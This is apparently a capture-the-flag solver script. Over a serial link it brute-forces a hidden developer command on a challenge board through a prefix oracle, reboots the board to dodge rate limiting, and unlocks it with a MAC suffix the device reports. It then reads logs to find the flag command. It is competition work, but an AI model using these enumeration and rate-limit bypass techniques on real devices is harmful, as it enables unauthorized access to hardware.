# python solver.py --port /dev/ttyUSB0 --suffix 0FE0CC

import argparse, re, time
import serial

ALPHABET = list("abcdefghijklmnopqrstuvwxyz") + [
    "!",
    "@",
    "-",
    "_",
]  # + list("rdlcumwfgypbvkjxqz") + ["!", "@"]
SP = " "
ASK = re.compile(r"(Enter MAC suffix|AUTH REQUIRED)", re.I)
WIN = re.compile(r"(unlocked|Access Granted|csaw\{|esc_?2026\{|flag\{)", re.I)
RE_VALID = re.compile(r"one or more commands start with\s+(.*)$", re.I)
RE_DEAD = re.compile(r"no command starts with\s+(.*)$", re.I)
RE_MAC = re.compile(r"MAC Suffix:\s*([0-9A-Fa-f]{6})", re.I)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", required=True)
    ap.add_argument("--baud", type=int, default=115200)
    ap.add_argument("--maxdepth", type=int, default=28)
    ap.add_argument(
        "--reset-every",
        type=int,
        default=20,
        help="pulse DTR/RTS to reboot after this many dead probes, "
        "keeping the rate-limit penalty near its 10ms floor (0=off)",
    )
    args = ap.parse_args()
    ser = serial.Serial(args.port, args.baud, timeout=0.1)
    time.sleep(2.0)
    stats = {"q": 0, "valid": 0, "dead": 0, "dead_since_reset": 0, "resets": 0}
    found = {"hit": False}
    auth = {"suffix": None}  # filled live from get_mac

    def drain(idle=0.15):
        t = time.time()
        while time.time() - t < 3:
            n = ser.in_waiting
            if n:
                ser.read(n)
                t = time.time()
            elif time.time() - t > idle:
                break
            else:
                time.sleep(0.02)

    def reset_board():
        # esptool-style reset-to-RUN pulse: IO0(DTR) high, toggle EN(RTS) low->high.
        # Reboots to normal firmware (NOT bootloader), clearing the RAM rate-limit counter.
        try:
            ser.setDTR(False)
            ser.setRTS(True)
            time.sleep(0.12)
            ser.setRTS(False)
            time.sleep(1.5)  # let it boot + print banner
        except Exception as e:
            print(f"[reset] DTR/RTS pulse failed: {e}", flush=True)
        drain(0.6)  # fully swallow the boot banner
        stats["dead_since_reset"] = 0
        stats["resets"] += 1

    def classify(resp, p):
        if ASK.search(resp) or WIN.search(resp):
            return "ASK"
        tgt = p.strip()
        for line in resp.splitlines():
            m = RE_VALID.search(line)
            if m and m.group(1).strip() == tgt:
                return "VALID"
            m = RE_DEAD.search(line)
            if m and m.group(1).strip() == tgt:
                return "DEAD"
        return "??"

    def query(p):
        def once():
            drain()
            ser.write(p.encode() + b"\r\n")
            ser.flush()
            buf = b""
            end = time.time() + 7.0
            while time.time() < end:
                ch = ser.read(ser.in_waiting or 1)
                if ch:
                    buf += ch
                if classify(buf.decode(errors="replace"), p) != "??":
                    time.sleep(0.2)
                    buf += ser.read(ser.in_waiting)
                    break
            return buf.decode(errors="replace")

        resp = once()
        k = classify(resp, p)
        stats["q"] += 1
        if k == "??":
            resp = once()
            k = classify(resp, p)
            stats["q"] += 1
        if k == "ASK":
            print(
                f"\n[+] DEV COMMAND = {p!r}  (discovery queries = {stats['q']})",
                flush=True,
            )
            drain()
            ser.write((auth["suffix"] + "\r\n").encode())
            ser.flush()
            time.sleep(2.5)
            print(
                "[+] suffix reply:\n   "
                + ser.read(ser.in_waiting)
                .decode(errors="replace")
                .strip()
                .replace("\n", "\n   "),
                flush=True,
            )

            # now in dev mode: HARVEST logs and DISCOVER the hinted command (nothing hardcoded)
            def read_until_idle(idle=0.4, timeout=6.0):
                b = b""
                last = time.time()
                while time.time() - last < timeout:
                    n = ser.in_waiting
                    if n:
                        b += ser.read(n)
                        last = time.time()
                    elif b and time.time() - last > idle:
                        break
                    else:
                        time.sleep(0.02)
                return b.decode(errors="replace")

            drain()  # swallow the unlock-banner tail first
            logs = ""
            for i in range(1, 101):
                ser.write(f"log{i}\r\n".encode())
                ser.flush()
                logs += (
                    read_until_idle()
                )  # read EACH log fully; NO mid-stream flush that drops the tail
            hint = re.search(
                r"[Rr]un\s+command\s+'?([A-Za-z0-9_\-]+)'?", logs
            ) or re.search(r"command\s+'([A-Za-z0-9_\-]+)'", logs)
            if hint:
                cmd = hint.group(1)
                print(f"[+] discovered flag command from logs: {cmd!r}", flush=True)
                drain()
                ser.write((cmd + "\r\n").encode())
                ser.flush()
                flagout = read_until_idle(idle=0.5, timeout=8.0)
                print(
                    "[+] " + cmd + ":\n   " + flagout.strip().replace("\n", "\n   "),
                    flush=True,
                )
                for m in re.finditer(
                    r"(?i)esc_?2026\{[^}]+\}|csaw\{[^}]+\}|flag\{[^}]+\}", flagout
                ):
                    print("\n[FLAG] " + m.group(), flush=True)
            else:
                print(
                    "[!] no 'Run command ...' hint found in log1..log100; dumping logs:\n"
                    + logs,
                    flush=True,
                )
            found["hit"] = True
        elif k == "VALID":
            stats["valid"] += 1
        elif k == "DEAD":
            stats["dead"] += 1
            stats["dead_since_reset"] += 1
            if (
                stats["dead"] % 10 == 0
            ):  # heartbeat so a dead-prefix stretch isn't silent
                print(
                    f"  ...{stats['q']} probes ({stats['dead']} dead), at {p!r}",
                    flush=True,
                )
            # keep the penalty floored during DISCOVERY only (never after unlock)
            if (
                args.reset_every
                and not found["hit"]
                and stats["dead_since_reset"] >= args.reset_every
            ):
                reset_board()
        return k

    # liveness check — fail LOUD instead of spinning silently
    ser.reset_input_buffer()
    ser.write(b"get_mac\r\n")
    ser.flush()
    time.sleep(1.2)
    wake = ser.read(ser.in_waiting).decode(errors="replace")
    print(
        "[link] get_mac ->",
        (wake.strip().splitlines() or ["(no response)"])[-1][:60],
        flush=True,
    )
    if "MAC Suffix" not in wake and "mode" not in wake and "oracle" not in wake.lower():
        print(
            "[!] board not responding. Press EN, confirm /dev/ttyUSB0, and that no other\n"
            "    program holds the port, then re-run. Aborting so you don't wait on a dead port.",
            flush=True,
        )
        ser.close()
        return

    # auto-capture the MAC suffix from the get_mac reply (device-supplied; nothing hardcoded)
    m = RE_MAC.search(wake)
    if m:
        auth["suffix"] = m.group(1).upper()
    if not auth["suffix"]:
        print(
            "[!] couldn't read MAC suffix from get_mac; aborting.",
            flush=True,
        )
        ser.close()
        return
    print(f"[link] MAC suffix = {auth['suffix']} (auto)", flush=True)

    def dfs(prefix, depth):
        if found["hit"] or depth > args.maxdepth:
            return
        any_single = False
        for c in ALPHABET:
            if found["hit"]:
                return
            if query(prefix + c) == "VALID":
                any_single = True
                print(f"[VALID] {prefix + c!r}", flush=True)
                dfs(prefix + c, depth + 1)
                if found["hit"]:
                    return
        if not any_single and not found["hit"]:  # dead-end -> continue via space
            for c2 in ALPHABET:
                if found["hit"]:
                    return
                if query(prefix + SP + c2) == "VALID":
                    print(
                        f"[VALID] {prefix + SP!r}\n[VALID] {prefix + SP + c2!r}",
                        flush=True,
                    )
                    dfs(prefix + SP + c2, depth + 2)
                    if found["hit"]:
                        return

    t0 = time.time()
    try:
        dfs("", 1)
    except KeyboardInterrupt:
        print("\n[interrupted]", flush=True)
    print("\n==== RESULT ====", flush=True)
    print(f"reached dev command : {found['hit']}", flush=True)
    print(
        f"total oracle queries: {stats['q']}  (valid={stats['valid']} dead={stats['dead']})",
        flush=True,
    )
    print(
        f"wall-clock          : {time.time() - t0:.1f}s",
        flush=True,
    )
    print(
        f"board resets        : {stats['resets']}  (DTR/RTS reboots to floor the penalty)",
        flush=True,
    )
    ser.close()


if __name__ == "__main__":
    main()
